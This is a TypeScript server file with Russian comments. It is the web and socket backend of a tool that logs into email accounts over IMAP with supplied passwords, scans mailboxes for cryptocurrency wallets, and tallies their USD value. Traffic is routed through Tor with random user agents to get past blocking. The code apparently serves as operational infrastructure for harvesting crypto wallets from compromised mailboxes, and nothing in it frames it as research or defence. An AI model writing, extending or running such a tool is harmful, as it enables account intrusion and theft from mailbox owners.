// server.ts - Express сервер + Socket.io

import express from 'express';
import http from 'http';
import { Server as SocketServer } from 'socket.io';
import { createImapClient } from './imap-client';
import { scanMailbox } from './scanner-engine';
import { getAllWallets } from './database';
import { BypassManager } from './bypass';
import { config } from './config';
import path from 'path';

const app = express();
const server = http.createServer(app);
const io = new SocketServer(server);

app.use(express.json());
app.use(express.static(path.join(__dirname, '../public')));

// API: получить все найденные кошельки
app.get('/api/wallets', async (req, res) => {
    try {
        const wallets = await getAllWallets();
        res.json({ success: true, wallets });
    } catch (error) {
        res.status(500).json({ success: false, error: String(error) });
    }
});

// API: статистика
app.get('/api/stats', async (req, res) => {
    const wallets = await getAllWallets();
    const totalValue = wallets.reduce((sum, w) => sum + (w.usdValue || 0), 0);
    res.json({
        success: true,
        stats: {
            totalWallets: wallets.length,
            totalValueUsd: totalValue,
            avgValueUsd: wallets.length ? totalValue / wallets.length : 0
        }
    });
});

// Socket.io: запуск сканирования
io.on('connection', (socket) => {
    console.log('🔌 Клиент подключился:', socket.id);
    
    socket.on('startScan', async (data: { 
        email: string; 
        password: string; 
        imapHost?: string;
        useTor?: boolean;
    }) => {
        try {
            const { email, password, imapHost, useTor = false } = data;
            
            // Настройка обхода блокировок
            const bypassManager = useTor ? new BypassManager({
                useTor: true,
                torHost: config.bypass.torHost,
                torPort: config.bypass.torPort,
                randomUserAgent: true,
                useRetries: true,
                maxRetries: 3
            }) : undefined;
            
            socket.emit('scanStatus', { status: 'connecting', message: 'Подключение к почте...' });
            
            const client = await createImapClient(email, password, imapHost, bypassManager);
            
            socket.emit('scanStatus', { status: 'scanning', message: 'Сканирование папок и писем...' });
            
            const found = await scanMailbox(client, email, bypassManager, (current, total) => {
                socket.emit('scanProgress', { current, total });
            });
            
            await client.logout();
            
            if (bypassManager) {
                bypassManager.stop();
            }
            
            socket.emit('scanComplete', { 
                success: true, 
                message: `Сканирование завершено! Найдено кошельков: ${found}`,
                foundCount: found 
            });
            
        } catch (error) {
            console.error('Scan error:', error);
            socket.emit('scanError', { 
                message: String(error),
                success: false 
            });
        }
    });
    
    socket.on('disconnect', () => {
        console.log('🔌 Клиент отключился:', socket.id);
    });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => {
    console.log(`🚀 Сервер запущен: http://localhost:${PORT}`);
    console.log(`📊 Статистика: http://localhost:${PORT}/api/stats`);
    console.log(`💰 Кошельки: http://localhost:${PORT}/api/wallets`);
});